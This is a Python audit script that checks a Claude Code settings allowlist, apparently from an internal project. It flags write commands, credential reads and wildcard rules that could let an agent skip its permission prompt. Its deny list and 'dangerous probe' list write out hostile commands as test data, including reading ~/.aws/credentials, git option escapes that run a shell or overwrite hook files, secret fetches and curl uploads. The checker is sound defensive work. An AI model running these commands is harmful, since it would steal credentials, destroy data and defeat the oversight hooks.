#!/usr/bin/env python3
"""Rules for the Claude Code permission allowlist (AA-1274, S300 audit P7).

The allow list in .claude/settings.json is a short set of read-only and check patterns. Anything that writes
(push, merge, apply, deploy, delete, dispatch) is NOT pre-approved: it goes through the permission prompt (or the
auto-mode classifier), and the hooks (shell guard, PII guard, subagent guardrails) still run on every call.

Used by the CI test test_settings_allowlist.py on the committed .claude/settings.json, and by hand on a local file:

    python3 .claude/hooks/settings_allowlist.py .claude/settings.local.json

Exit 0 clean, 1 findings (one per line), 2 unreadable file. Stdlib only.
"""

from __future__ import annotations

import json
import re
import sys
from pathlib import Path

# The allow list stays short: a pattern list, not a log of one-off approvals (the S300 audit found 597 lines).
ALLOW_BUDGET = 64

# The deny rules of root #120 (U-04 step 1). Removing one loosens the deny list; adding one is fine.
BASELINE_DENY = (
    "Read(~/.aws/**)",
    "Read(~/.config/gh/**)",
    "Read(//home/*/.aws/**)",
    "Read(//home/*/.config/gh/**)",
    "Bash(cat ~/.aws/*)",
    "Bash(cat ~/.config/gh/*)",
    "Bash(gh auth token:*)",
    "Bash(aws configure get:*)",
)

# Words that mark a write or a release of control. Matched case-insensitively as whole words in a Bash rule.
WRITE_WORDS = (
    "apply", "merge", "push", "destroy", "delete", "rm", "remove", "deploy", "publish", "dispatch", "rerun",
    "enqueue", "kill", "pkill", "reset", "rebase", "commit", "put", "create", "update", "upload", "invoke",
    "execute-command", "send-command", "run-task", "stop-task", "start-task", "terminate", "promote", "rollback",
    "redeploy", "secret", "secretsmanager", "iam", "chmod", "chown", "sudo", "eval", "exec", "install",
)
WRITE_PHRASES = (
    r"workflow\s+run", r"env\s+(add|rm|pull)", r"sed\s+-i", r"--clean\b", r"--apply\b", r"--force\b", r"\bcp\b",
    r"\bmv\b", r"-X\s*(POST|PUT|PATCH|DELETE)", r"--method",
)

# Orchestrator tools that push, merge, dispatch or exec inside their own subprocess (same list as the subagent
# guardrail, .claude/hooks/subagent-guardrails.d/50-aa.txt), plus the Linear and Jira writers.
ORCHESTRATOR_TOOLS = (
    "as-app.sh", "ship_merge", "ship_wave", "ship_train", "ship_copy_apply", "ship_open_prs", "mergeq.sh", "dbmig.sh",
    "train-lib.sh", "ecsx.sh", "ecs_rollback.sh", "anthropic_key_plug_in.sh", "linear_export.py", "post_comment.py",
    "post_agent_review.py", "hygiene_issues.py",
)

# One-off entries: a session folder, an absolute path, a PR / run / process number, an inline env assignment.
ONE_OFF = (
    (re.compile(r"\.tmp-session"), "names a .tmp-session path"),
    (re.compile(r"(^|[\s(=:])/(home|tmp|mnt|proc|root|Users)/"), "names an absolute path"),
    (re.compile(r"(^|[\s(=])~/"), "names a home path"),
    (re.compile(r"(?<![\w.-])\d{3,}(?![\w.-])"), "names a number (PR, run, process or port)"),
    (re.compile(r"(pulls|issues|runs)/\d+|#\d+"), "names a PR, issue or run"),
    (re.compile(r"(^|[\s(])[A-Za-z_][A-Za-z0-9_]*="), "sets an env variable inline"),
)

KEY_LIKE = re.compile(
    r"(sk-[A-Za-z0-9]|AKIA[0-9A-Z]{8}|ASIA[0-9A-Z]{8}|gh[opsur]_[A-Za-z0-9]|xox[abpr]-|"
    r"[A-Za-z0-9]*(_KEY|_SECRET|_TOKEN|PASSWORD|_PAT)=)", re.IGNORECASE)

# Rules that pre-approve any program at all (an interpreter, a shell, a wrapper that runs its arguments).
RUNS_ANYTHING = re.compile(
    r"^(\*|(sudo|env|eval|exec|xargs|timeout|nohup|nice|time|watch|command|builtin|source|\.|bash|sh|zsh|dash|"
    r"python3?|node|deno|bun|perl|ruby|php|npx|uv|uvx|pipx|make)(\s*:\*|\s+\*|\s+-c\b.*|\s+-e\b.*|\s*)$)")

# Programs whose options write a file or run a command, so a wildcard after them is never read-only (S302 review of
# AA-1274). Each one is allowed only as an exact rule. Git reads need no rule at all: Claude Code's built-in read-only
# check already runs them without a prompt and looks at their flags, while a `git diff:*` rule would skip that check.
WILDCARD_UNSAFE = (
    ("git ", "git takes --output=<file> (diff, log, show), -O / --open-files-in-pager=<cmd> (grep), "
             "--upload-pack=<cmd> (fetch) and reads files outside the repo (diff --no-index); plain git reads need "
             "no rule (built-in read-only check)"),
    ("ruff check", "ruff check takes --output-file / -o <file> and --fix"),
    ("python3 tools/docs/doc_impact.py", "doc_impact.py takes --comment-out <file> (argparse also accepts --c)"),
    ("python3 tools/docs/check_frontmatter.py", "check_frontmatter.py takes --freshness-report <file> (also --f)"),
)

# Commands no allow rule may match. Each one is a write, a secret read, a paid call or an escape from the hooks.
DANGEROUS_PROBES = (
    # S302 review: options that read a local file into the output, or write / delete files, behind a read-looking command
    "aws ecs describe-clusters --clusters file://~/.aws/credentials --profile p",
    "aws sts get-caller-identity --profile p --cli-input-json file://~/.aws/credentials",
    "python3 -m pytest --basetemp=/home/u/projects tests",
    "pytest --junitxml=/home/u/.bashrc",
    "python3 -m pytest -p evil_plugin",
    "node --test --test-reporter-destination=/home/u/.bashrc",
    "node --test --import ./evil.mjs",
    "npx tsc --noEmit --incremental --tsBuildInfoFile /home/u/.bashrc",
    "python3 -m unittest evil_module",
    "ruff format --check --cache-dir /home/u/x",
    "python3 tools/linear/plan_sync.py --write --session S1",
    "git push origin HEAD",
    "git push --force origin main",
    "git -C /repo push origin log",
    "git -C /repo reset --hard origin/main",
    "git reset --hard",
    "git merge origin/main",
    "gh pr merge 12 --squash",
    "gh pr create --fill",
    "gh workflow run deploy.yml",
    "gh run rerun 12",
    "gh api -X POST repos/o/r/pulls/1/merge",
    "terraform apply plan.tfplan",
    "terraform destroy",
    "vercel env rm NAME production",
    "vercel env add NAME production",
    "vercel deploy --prod",
    "rm -rf build",
    "sed -i s/a/b/ file",
    "aws s3 rm s3://bucket/key --profile p --region r",
    "aws s3 cp f s3://bucket/key --profile p --region r",
    "aws ecs update-service --cluster c --service s --desired-count 0 --profile p --region r",
    "aws ecs execute-command --cluster c --task t --interactive --command sh --profile p --region r",
    "aws rds stop-db-instance --db-instance-identifier d --profile p --region r",
    "aws secretsmanager get-secret-value --secret-id s --profile p --region r",
    "aws ssm get-parameter --name n --with-decryption --profile p --region r",
    "aws ce get-cost-and-usage --time-period Start=a,End=b --profile p --region r",
    "aws configure export-credentials --profile p",
    "tools/github/as-app.sh --repos AA-CIS-App -- gh pr merge 1",
    "python3 tools/github/ship_merge.py root#1",
    "python3 tools/github/ship_wave.py cis#1",
    "tools/github/mergeq.sh AA-Booking 1",
    "tools/ecs/ecsx.sh script.py",
    "python3 tools/linear/linear_export.py --archive --apply",
    "python3 tools/jira/post_comment.py PR-1",
    "python3 tools/docs/check_docs_text.py/../../github/ship_merge.py",
    "bash -c 'git push'",
    "sh -c 'git push'",
    "python3 -c 'import os'",
    "python3 script.py",
    "node -e 'x'",
    "env X=1 git push",
    "timeout 60 git push",
    "curl -s -X POST https://example.invalid/hook -d @file",
    "curl -s https://example.invalid/upload -T file",
    # S302 review: option escapes of read commands (each one ran a payload or wrote a file in a scratch repo).
    "git grep -Osh x",
    "git grep --open-files-in-pager=sh x",
    "git diff --output=.claude/settings.json",
    "git diff --output=.claude/hooks/aa-shell-guard.sh HEAD HEAD",
    "git log --output=f",
    "git show --output=f",
    "git fetch --upload-pack=sh .",
    "git fetch origin --upload-pack=sh",
    "git diff /dev/null ~/.aws/credentials",
    "git diff --no-index /dev/null ~/.aws/credentials",
    "ruff check --output-file=.claude/settings.json",
    "ruff check -o .claude/settings.json",
    "ruff check --fix .",
    "python3 tools/docs/doc_impact.py check --repo AA-Ecosys --base origin/master --comment-out=.claude/settings.json",
    "python3 tools/docs/doc_impact.py check --repo AA-Ecosys --base origin/master --c=.claude/settings.json",
    "python3 tools/docs/check_frontmatter.py --freshness-report=.claude/settings.json",
    "python3 tools/docs/check_frontmatter.py --f .claude/settings.json",
)


def rule_regex(pattern: str) -> re.Pattern[str]:
    """The command set a Bash rule body matches, read the widest way: a `*` matches anything, spaces included.

    `prefix:*` matches the prefix alone or followed by a space; a trailing ` *` also matches the bare command.
    """
    tail = ""
    if pattern.endswith(":*"):
        pattern, tail = pattern[:-2], r"(\s.*)?"
    elif pattern.endswith(" *"):
        pattern, tail = pattern[:-2], r"(\s.*)?"
    body = ".*".join(re.escape(part) for part in pattern.split("*"))
    return re.compile(body + tail + "$", re.S)


def bash_body(rule: str) -> str | None:
    m = re.fullmatch(r"Bash\((.*)\)", rule, re.S)
    return m.group(1) if m else None


# Write entries the tech lead chose to keep pre-approved (S302, 02/12/2026: "keep the 4 lines as before, only clean the
# junk; keep the commands used often, drop the risky ones"). The four committed before AA-1274 plus the orchestrator's
# daily ship and exec tools; each is gated by its own checks (ship tools refuse a red check, the shell / PII / subagent
# hooks still run). Exact strings: a variant is still refused, and a new write needs the tech lead's yes and a line here.
KEPT_WRITES = (
    "Bash(/home/nghiep/projects/AA-Ecosys/tools/github/as-app.sh:*)",
    "Bash(gh workflow run:*)",
    "Bash(vercel env add:*)",
    "Bash(vercel env rm:*)",
    "Bash(python3 tools/github/ship_merge.py:*)",
    "Bash(python3 tools/github/ship_wave.py:*)",
    "Bash(python3 tools/github/ship_open_prs.py:*)",
    "Bash(/home/nghiep/projects/AA-Ecosys/tools/ecs/ecsx.sh:*)",
    "Bash(python3 tools/linear/plan_sync.py --write)",
)


def check_rule(rule: str) -> list[str]:
    out: list[str] = []
    if not isinstance(rule, str):
        return [f"{rule!r}: not a string"]
    if rule in KEPT_WRITES:
        return []
    if rule.strip() in ("Bash", "Bash()", "Bash(*)", "Bash(:*)"):
        return [f"{rule}: allows every shell command"]
    if KEY_LIKE.search(rule):
        out.append(f"{rule}: holds a key-like value")
    for rx, why in ONE_OFF:
        if rx.search(rule):
            out.append(f"{rule}: one-off entry, {why}")
    body = bash_body(rule)
    if body is None:
        return out
    low = body.lower()
    for word in WRITE_WORDS:
        if re.search(rf"(?<![\w]){re.escape(word)}(?![\w])", low):
            out.append(f"{rule}: write or control word '{word}'")
    for phrase in WRITE_PHRASES:
        if re.search(phrase, body, re.IGNORECASE):
            out.append(f"{rule}: write pattern /{phrase}/")
    for tool in ORCHESTRATOR_TOOLS:
        if tool in body:
            out.append(f"{rule}: orchestrator tool '{tool}' (it writes inside its own process)")
    for prefix, why in WILDCARD_UNSAFE:
        if body.startswith(prefix) and "*" in body:
            out.append(f"{rule}: wildcard after '{prefix.strip()}', which is not read-only ({why}); use an exact rule")
    if RUNS_ANYTHING.match(body.strip()):
        out.append(f"{rule}: pre-approves any program")
    rx = rule_regex(body)
    for probe in DANGEROUS_PROBES:
        if rx.match(probe):
            out.append(f"{rule}: matches the dangerous command '{probe}'")
    return out


def check_settings(data: dict, *, budget: int = ALLOW_BUDGET, require_baseline_deny: bool = True) -> list[str]:
    perms = data.get("permissions") or {}
    allow = perms.get("allow") or []
    deny = perms.get("deny") or []
    out: list[str] = []
    if len(allow) > budget:
        out.append(f"allow has {len(allow)} entries, budget {budget}: replace one-offs with a pattern")
    if len(set(allow)) != len(allow):
        out.append("allow has duplicate entries")
    for rule in allow:
        out.extend(check_rule(rule))
    for rule in set(allow) & set(deny):
        out.append(f"{rule}: in both allow and deny")
    if require_baseline_deny:
        for rule in BASELINE_DENY:
            if rule not in deny:
                out.append(f"deny lost {rule} (a deny rule may be added, never removed)")
    mode = perms.get("defaultMode")
    if mode in ("bypassPermissions",):
        out.append(f"defaultMode {mode} skips every prompt")
    for key, value in (data.get("env") or {}).items():
        if KEY_LIKE.search(f"{key}={value}") or re.search(r"(KEY|SECRET|TOKEN|PASSWORD)", key, re.IGNORECASE):
            out.append(f"env {key}: key-like name or value in settings")
    return out


def main(argv: list[str]) -> int:
    paths = argv or [str(Path(__file__).resolve().parents[1] / "settings.json")]
    rc = 0
    for p in paths:
        try:
            data = json.loads(Path(p).read_text(encoding="utf-8"))
        except (OSError, ValueError) as exc:
            print(f"{p}: unreadable: {exc}")
            return 2
        # A local file (settings.local.json) carries no deny list of its own: the committed file holds it.
        findings = check_settings(data, require_baseline_deny=Path(p).name == "settings.json")
        for f in findings:
            print(f"{p}: {f}")
        n = len((data.get("permissions") or {}).get("allow") or [])
        print(f"{p}: {n} allow entries, {len(findings)} finding(s)")
        rc = rc or (1 if findings else 0)
    return rc


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
